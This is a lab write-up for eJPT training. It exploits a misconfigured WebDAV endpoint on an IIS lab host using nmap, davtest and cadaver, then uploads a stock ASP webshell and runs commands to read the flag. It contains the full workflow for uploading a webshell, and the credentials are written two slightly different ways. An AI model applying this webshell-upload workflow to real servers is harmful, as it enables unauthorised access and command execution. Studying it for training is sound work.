---
title: "Windows:IIS Server DAVTest - eJPT Writeup"
date: 2026-12-23 00:00:00 +0700
categories: [eJPT, Web]
tags: [IIS Server, WebDAV, webshell]
# image: /assets/img/posts/box-name/cover.png   # optional cover image
---

> WebDAV exploitation with webshells using davtest tools and cadaver 
{: .prompt-info }

## Overview

WebDAV (Web-based Distributed Authoring and Versioning) is a set of extensions to the HTTP protocol which allow users to collaboratively edit and manage files on remote web servers. However, if the server has some misconfigurations throughout the process, we can exploit it using webshells

- **Target:** `10.10.38.3`
- **Attacker:** `10.10.38.2`
- **OS: Linux and Windows Server**

## Recon

```bash
sudo nmap -Pn -sS -F 10.10.38.3
```

![Recon scan](/assets/posts/windows-iis-webdav/recon.png)
_Nmap results_

## Enumeration

We can see port 80 is open, let's run a http-enum script with nmap to scan for vulnerabilities.

```bash
nmap --script=http-enum -sV -p80 demo.ine.local
```



## Vulnerability
The web server has an endpoint which is /webdav/ and it is confirmed to be a potential vulnerabilty 

![Vuln](/assets/posts/windows-iis-webdav/vuln.png)
_Nmap script scan_

## Exploitation

Let's use a tool called DAVTest with the credentials provided which is bob:password123_321

```bash
davtest -auth 'bob:password_123321' -url http://demo.ine.local/webdav/

```

![Davtest](/assets/posts/windows-iis-webdav/davtest.png)
_DAVTest Run Result_

As I can see in the result, I can executed three types of files which is .asp, text, and html

Kali Linux already have .asp backdoor that I can use which is webshell.asp

The file is located in "/usr/share/webshells/asp/" directory. 

I am going to use cadaver in order to upload the webshell 

```bash
cadaver http://demo.ine.local/webdav
```
![Cadaver](/assets/posts/windows-iis-webdav/cadaver.png)
_Use this command to upload the webshell_

```bash
put /usr/share/webshells/asp/webshell.asp
``` 

Let's visit the browser and confirm whether the webshell works or not 

![Shell](/assets/posts/windows-iis-webdav/shell.png)
_whoami works_ 

Now let's find where the flag is located 

```bash
dir C:\
```

![flag](/assets/posts/windows-iis-webdav/flag_located.png)
_The flag is located in the C directory_

Now use the type command to read the flag 

```bash
type C:\flag.txt
```

![flag](/assets/posts/windows-iis-webdav/flag.png)
_The flag is 0cc175b9c0f1b6a831c399e269772661_
## Proof / Loot

- Flag:0cc175b9c0f1b6a831c399e269772661
- Credentials: bob:password123_321

## Lessons Learned

- use http-enum script to identify potential vulnerabilty when there is a web server open 
- cadaver is a tool for uploading files on webdav 
- to connect to the WebDav server, there must be legitimate credentials
- The first step of the exploitation process will involve identifying whether WebDAV has been configured to run on the IIS web server 
